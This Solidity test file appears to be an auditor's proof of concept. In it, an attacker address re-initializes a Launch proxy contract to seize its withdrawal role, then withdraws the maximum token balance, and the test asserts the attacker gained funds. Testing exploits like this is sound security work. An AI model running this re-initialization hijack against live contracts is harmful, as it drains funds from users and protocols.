// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(launch));
        _victim(testWithdrawalAddress);
        _measureToken(address(currency));

        _setupGroupAndParticipate();

        bytes memory data = abi.encodeWithSelector(
            Launch.initialize.selector, attacker, testLaunchId, attacker, uint8(18)
        );
        vm.startPrank(attacker);
        bool ok = _bypass("attacker re-initializes proxy to seize WITHDRAWAL_ROLE", address(launch), data);
        vm.stopPrank();
        assertTrue(ok, "initialize hijack failed");

        vm.startPrank(attacker);
        (bool okW,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), type(uint256).max)
        );
        vm.stopPrank();
        assertTrue(okW, "withdraw failed");
        assertGt(
            currency.balanceOf(attacker),
            0,
            "attacker gained no funds: hardcoded/front-run withdrawal address claim not reproducible"
        );
    }

    function _setupGroupAndParticipate() private {
        _setupLaunchGroup();
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory signature = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(
            address(launch), _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();
    }
}
